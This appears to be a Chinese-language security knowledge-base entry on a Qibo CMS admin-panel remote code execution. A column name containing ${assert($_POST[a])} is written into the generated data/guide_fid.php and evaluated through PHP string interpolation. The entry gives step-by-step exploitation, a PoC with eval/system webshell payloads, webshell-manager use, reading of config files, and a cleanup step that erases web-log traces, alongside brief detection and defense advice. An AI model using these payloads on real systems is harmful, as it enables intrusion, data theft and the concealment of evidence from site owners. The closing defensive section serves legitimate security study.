---
id: web-php-rce-qibo-cms-admin-guide-fid-column-name-assert-interpolation
title: 齐博CMS 后台栏目名写 data/guide_fid.php getshell：添加栏目名 ${assert($_POST[a])} 进入双引号 PHP 字符串插值求值
type: scenario
domain: web
path: web/php/rce
technique: qibo-cms-admin-column-name-guide-fid-interpolation-webshell
tags:
- php
- cms
- qibo
- rce
- code-injection
- string-interpolation
- variable-interpolation
- webshell
- admin
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1420
  verified_at: '2026-12-20T11:27:21+08:00'
  notes: 已对照原文与全部19张图核对：后台栏目名字段、guide_fid.php 第16行 ${assert($_POST[a])} 插值与 Cknife 目录列表一致；assert 字符串求值依赖 PHP 5 环境未实测
url: /docs/web/php/rce/web-php-rce-qibo-cms-admin-guide-fid-column-name-assert-interpolation/
draft: false
kb_aliases:
- 齐博CMS 后台 getshell
- guide_fid.php 后门
- 栏目名 ${assert($_POST[a])}
- 齐博 添加栏目 插值
- $GuideFid 代码执行
- 后台栏目名写缓存 getshell
---

## 一句话结论

齐博CMS 后台“添加栏目/分类”时，栏目名称未做代码级过滤就被写进 CMS 自动生成的 PHP 缓存文件 `data/guide_fid.php`，形如 `$GuideFid[43]="<a href='...' class='guide_menu'>...${assert($_POST[a])}</a>";`；只要该文件被请求或 include，PHP 解析双引号字符串时会对 `${...}` 里的表达式求值，`assert($_POST['a'])` 在 PHP 5 下把 POST 参数 `a` 当 PHP 代码执行，从而形成可用菜刀/蚁剑连接的一句话后门。前提是先拿到后台超级管理员（同一篇文章中由 activate.php SQL 注入读出超管账号口令后登录）。

## 原理

- **写入点**：登录后台后在“栏目管理 → 添加栏目/分类”把名称填成 `${assert($_POST[a])}`（原文参数：所属分类=现有分类、模型=文章模型、设为大分类）；CMS 把栏目名存库后，生成栏目导航缓存 `/data/guide_fid.php` 时直接把栏目名拼进生成代码（原文文件第 16 行）：

  ```php
  $GuideFid[43]="<a href='$webdb[www_url]' class='guide_menu'>&gt;首页</a> -8... href='list.php?fid=43' class='guide_menu'>${assert($_POST[a])}</a>";
  ```

  data 目录下还有 all_fid.php、fu_guide_fid.php 等同类生成文件。
- **为什么执行**：PHP 双引号字符串支持复杂语法 `${expr}`，花括号内的表达式会在字符串解析阶段求值再参与拼接。`"${assert($_POST[a])}"` 会调用 `assert($_POST['a'])`——PHP 5.x（原文环境为 wamp/PHP 5 时代）把字符串参数当作 PHP 代码执行；其返回值（bool 转 "1"/""）只是被用作变量名，副作用已发生。
- **为什么不用闭合引号**：载荷只需要 `$ { } ( ) [ ] _` 和标识符，不含引号与分号，绕开只过滤引号/分号或只做长度限制的栏目名校验（原文该字段未见过滤）。
- **触发方式**：访问任何 include/require guide_fid.php 的页面（站点导航、列表页）或直接访问 `/data/guide_fid.php`，该语句被解析求值；之后每次请求带上 POST 参数 `a=<PHP 代码>` 都会执行，可被菜刀（原文 Cknife 1.0）等工具当作一句话木马管理（可列目录、上传、翻 data 目录里的 admin.php、config.php 等）。
- **为何是后台 getshell 的优选**：只需一个后台栏目管理表单字段 + CMS 自带“生成 PHP 缓存文件”的机制，无需插件、上传点或模板编辑权限。

## 触发条件

- 已登录齐博CMS 管理后台且拥有栏目管理权限（超级管理员；同一篇文章里通过 activate.php SQL 注入 + MD5 破解获得 admin666 账号）。
- 后台“添加栏目/分类”的名称字段可写入未转义内容，CMS 会据此重新生成 `data/guide_fid.php`（data 目录可写；原文环境 wamp/Windows）。
- 目标 PHP 版本执行字符串断言：PHP 5.x 默认；PHP 7 需要 `zend.assertions=1`（生产默认 -1 不执行）；PHP 8 行为已变（需实测）。
- 站点会解析 `data/guide_fid.php`（通常被首页/导航 include，或可直接 HTTP 访问）。

## 利用步骤

1. 进入后台“栏目管理 → 添加栏目/分类”。
2. 名称填 `${assert($_POST[a])}`，所属分类选“现有分类”，模型选文章模型，设为大分类，提交。
3. 查看 `data/guide_fid.php`（或通过已验证的文件读取/后台查看），确认出现 `$GuideFid[<fid>]="...>${assert($_POST[a])}</a>";`。
4. 用菜刀/蚁剑连接 `http://target/data/guide_fid.php`（一句话参数 `a`），或在浏览器/curl 里 POST `a=phpinfo();` 验证。
5. 通过后门执行命令、写文件、读取 `data/admin.php`/`data/config.php`（含数据库/配置信息）等，为进一步提权或横向提供条件。
6. 清理：删除该栏目并重新生成/恢复 `guide_fid.php`，清理 Web 日志中带 `a=` 的请求。

## PoC

```text
# 后台“添加栏目/分类”表单
名称 = ${assert($_POST[a])}
所属分类 = 现有分类；模型 = 文章模型；设为大分类；提交

# CMS 生成的 data/guide_fid.php（节选）
$GuideFid[43]="<a href='...' class='guide_menu'>...>${assert($_POST[a])}</a>";

# 触发执行（浏览器/curl 或菜刀，参数 a 为 PHP 代码）
POST /data/guide_fid.php  a=phpinfo();
POST /data/guide_fid.php  a=@eval($_POST['x']);   # 再用 x=... 传明文代码
```

原文用 Cknife 1.0 连接 `127.0.0.1` 的该后门，列出的即 `D:\wamp64\www\data\` 目录（admin.php、ad_cache.php、all_area.php、all_fid.php、config.php、fu_guide_fid.php 等）。

## 变体与关联

- 变体：载荷换成 `${eval($_POST[a])}`、`${system($_REQUEST[c])}` 等其它会在字符串求值阶段执行的表达式；PHP 7+ 下若 assert 不可用改用其它可调用函数。
- 变体：同类“栏目名/分类名/缓存文件名写入生成 PHP 文件”的中文 CMS 后台 getshell 很多，落点文件名与拼接方式不同，sink 相同。
- 关联：[[web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection]]（PHP 双引号 `${...}` 插值求值通用原理）、[[web-php-rce-imageuploader-pluginconfig-newpath-interpolation-getshell]]（同 sink：后台参数写配置 PHP 文件插值）、[[web-php-rce-self-log-write-require-once-interpolation]]（同 sink：写日志文件后 require_once 插值）、[[web-generic-sqli-qibo-cms-activate-md5-id-mymd5-username-updatexml]]（同文前半段：activate.php SQL 注入拿超管账号）、[[crypto-prng-qibo-cms-mymd5-microtime-seed-brute-passport-cookie-key-recovery]]（同文：恢复 mymd5 密钥伪造激活序列）。
- 边界：需后台管理员权限；PHP 8 或 `zend.assertions=-1` 时 assert 不执行字符串，需换 payload；若 CMS 生成栏目缓存时对名称做了 htmlspecialchars/单引号包裹则失效。

## 检测与防御

- 检测：后台栏目名/分类名中出现 `${`、`assert(`、`eval(`、`$_POST` 等特征；`data/guide_fid.php`、`fu_guide_fid.php` 等生成文件被修改或出现 assert/eval 文本；Web 日志中 `/data/guide_fid.php` 收到带 `a=` 的 POST 请求；后台栏目创建操作审计。
- 防御：栏目名等会进入生成 PHP 文件的字段做白名单/转义（生成时用 `var_export`、单引号字符串或彻底过滤 `${`/`$`），生成文件应放不可直接 HTTP 访问目录（nginx/apache 拒绝 data/*.php 或只允许 include）；生产 PHP 设 `zend.assertions=-1`，升级 PHP 8；后台强口令 + 二次验证 + 操作审计；及时修复前置 SQL 注入与 mymd5 弱密钥问题。
